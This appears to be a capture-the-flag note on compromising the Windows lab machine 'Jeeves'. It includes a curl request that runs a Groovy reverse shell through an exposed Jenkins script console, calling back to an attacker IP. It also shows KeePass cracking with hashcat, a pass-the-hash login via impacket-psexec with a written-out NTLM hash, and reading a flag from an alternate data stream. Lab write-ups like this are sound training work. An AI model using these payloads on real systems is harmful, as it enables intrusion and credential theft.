---
tags:
---
# Enumeration

| Property              | Value   |
| --------------------- | ------- |
| IP                    |         |
| OS family             | Windows |
| Ports                 |         |
| Domain                |         |
| Hostname              | Jeeves  |
| Web server            |         |
| Web server language   |         |
| Web server frameworks |         |

## Foothold
Initial enumeration
- Interesting services: http, smb, 50000 (http)
- Cred brute-forcing services: smb

50000
- Has Jetty page with not much else -> 9.4.z-SNAPSHOT doesn't seem to be vulnerable, but the web app dir might be useful for command execution later
- Brute-forcing with feroxbuster and RAFTLARGE finds /askjeeves/script for a reverse shell as kohsuke![[Pasted image 20251110191359.png]]
- Alternative Jenkins shell: New Item -> Freestyle Project -> Add Build Step "Execute Windows batch command" -> "Build now" at the job dashboard

http
- Inputting `'` in the Jeeves input space gives an MSSQL error![[Pasted image 20251110190219.png]]
	- It's actually just an HTML page with a screenshot of an error though, no input is actually being used
	- Gives info on webroot: `C:/webroot/Sock_Puppets/App_Code/Data Access.cs`

smb


Commands
```bash
nmapy $ip

feroxbuster -u http://$ip:50000 -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt # Finds /askjeeves/ which is actually a Jenkins server

# Jenkins script shell
curl 'http://10.10.10.63:50000/askjeeves/script' \
  -X POST \
  -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' \
  -H 'Accept-Language: en-US,en;q=0.5' \
  -H 'Accept-Encoding: gzip, deflate' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: http://10.10.10.63:50000' \
  -H 'Connection: keep-alive' \
  -H 'Referer: http://10.10.10.63:50000/askjeeves/script' \
  -H 'Cookie: JSESSIONID.2e5b9456=node0gebp69vqvq9n8rjha139cxd16.node0; screenResolution=2560x1334' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'Priority: u=0, i' \
  --data-raw 'script=String+host%3D%2210.10.14.48%22%3B%0D%0Aint+port%3D443%3B%0D%0AString+cmd%3D%22cmd.exe%22%3B%0D%0AProcess+p%3Dnew+ProcessBuilder%28cmd%29.redirectErrorStream%28true%29.start%28%29%3BSocket+s%3Dnew+Socket%28host%2Cport%29%3BInputStream+pi%3Dp.getInputStream%28%29%2Cpe%3Dp.getErrorStream%28%29%2C+si%3Ds.getInputStream%28%29%3BOutputStream+po%3Dp.getOutputStream%28%29%2Cso%3Ds.getOutputStream%28%29%3Bwhile%28%21s.isClosed%28%29%29%7Bwhile%28pi.available%28%29%3E0%29so.write%28pi.read%28%29%29%3Bwhile%28pe.available%28%29%3E0%29so.write%28pe.read%28%29%29%3Bwhile%28si.available%28%29%3E0%29po.write%28si.read%28%29%29%3Bso.flush%28%29%3Bpo.flush%28%29%3BThread.sleep%2850%29%3Btry+%7Bp.exitValue%28%29%3Bbreak%3B%7Dcatch+%28Exception+e%29%7B%7D%7D%3Bp.destroy%28%29%3Bs.close%28%29%3B&Jenkins-Crumb=c4c696401019664a2dc6d52220473d35&json=%7B%22script%22%3A+%22String+host%3D%5C%2210.10.14.48%5C%22%3B%5Cnint+port%3D443%3B%5CnString+cmd%3D%5C%22cmd.exe%5C%22%3B%5CnProcess+p%3Dnew+ProcessBuilder%28cmd%29.redirectErrorStream%28true%29.start%28%29%3BSocket+s%3Dnew+Socket%28host%2Cport%29%3BInputStream+pi%3Dp.getInputStream%28%29%2Cpe%3Dp.getErrorStream%28%29%2C+si%3Ds.getInputStream%28%29%3BOutputStream+po%3Dp.getOutputStream%28%29%2Cso%3Ds.getOutputStream%28%29%3Bwhile%28%21s.isClosed%28%29%29%7Bwhile%28pi.available%28%29%3E0%29so.write%28pi.read%28%29%29%3Bwhile%28pe.available%28%29%3E0%29so.write%28pe.read%28%29%29%3Bwhile%28si.available%28%29%3E0%29po.write%28si.read%28%29%29%3Bso.flush%28%29%3Bpo.flush%28%29%3BThread.sleep%2850%29%3Btry+%7Bp.exitValue%28%29%3Bbreak%3B%7Dcatch+%28Exception+e%29%7B%7D%7D%3Bp.destroy%28%29%3Bs.close%28%29%3B%22%2C+%22%22%3A+%22String+host%3D%5C%2210.10.14.48%5C%22%3B%5Cnint+port%3D443%3B%5CnString+cmd%3D%5C%22cmd.exe%5C%22%3B%5CnProcess+p%3Dnew+ProcessBuilder%28cmd%29.redirectErrorStream%28true%29.start%28%29%3BSocket+s%3Dnew+Socket%28host%2Cport%29%3BInputStream+pi%3Dp.getInputStream%28%29%2Cpe%3Dp.getErrorStream%28%29%2C+si%3Ds.getInputStream%28%29%3BOutputStream+po%3Dp.getOutputStream%28%29%2Cso%3Ds.getOutputStream%28%29%3Bwhile%28%21s.isClosed%28%29%29%7Bwhile%28pi.available%28%29%3E0%29so.write%28pi.read%28%29%29%3Bwhile%28pe.available%28%29%3E0%29so.write%28pe.read%28%29%29%3Bwhile%28si.available%28%29%3E0%29po.write%28si.read%28%29%29%3Bso.flush%28%29%3Bpo.flush%28%29%3BThread.sleep%2850%29%3Btry+%7Bp.exitValue%28%29%3Bbreak%3B%7Dcatch+%28Exception+e%29%7B%7D%7D%3Bp.destroy%28%29%3Bs.close%28%29%3B%22%2C+%22Jenkins-Crumb%22%3A+%22c4c696401019664a2dc6d52220473d35%22%7D&Submit=Run'
```


Reverse shell and user flag screenshot
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| OS name        |       |
| Kernel version |       |
| Mounts         |       |
| Hostname       |       |
| Webapp home    |       |

Local as kohsuke
- Have SeImpersonate![[Pasted image 20251110191848.png]]

Commands (local)
```bash
whoami
whoami /priv  # Couldn't exploit though

ls -R C:/Users/kohsuke  # Finds C:\Users\kohsuke\Documents\CEH.kdbx
.\hashcat.exe -a 0 -d 1 -m 13400 .\temp.txt .\rockyou.txt --username  # moonshine1
keepassdump CEH.kdbx moonshine1
nxc smb $ip -u users.txt -H ntlms.txt
impacket-psexec $user@$ip -hashes :e0fb1fb85756c24235ff238cbe81fe00
cat C:/Users/Administrator/Desktop/hm.txt # Says the flag is somewhere else

# Read the flag from alternate data streams from hm.txt
dir /R  # Or `ls | gi -Stream *`
cat hm.txt -Stream root.txt
```

Commands (remote)
```bash
```

Shell and root/system flag screenshot
![[Pasted image 20251110200831.png]]
# Data
Users

| Username | Password | Hash | Email | Comments |
| -------- | -------- | ---- | ----- | -------- |
|          |          |      |       |          |
|          |          |      |       |          |
|          |          |      |       |          |

# Exploitation commands
```bash
```

# Flags

| user.txt |     |
| -------- | --- |
| root.txt |     |
# Lessons learned
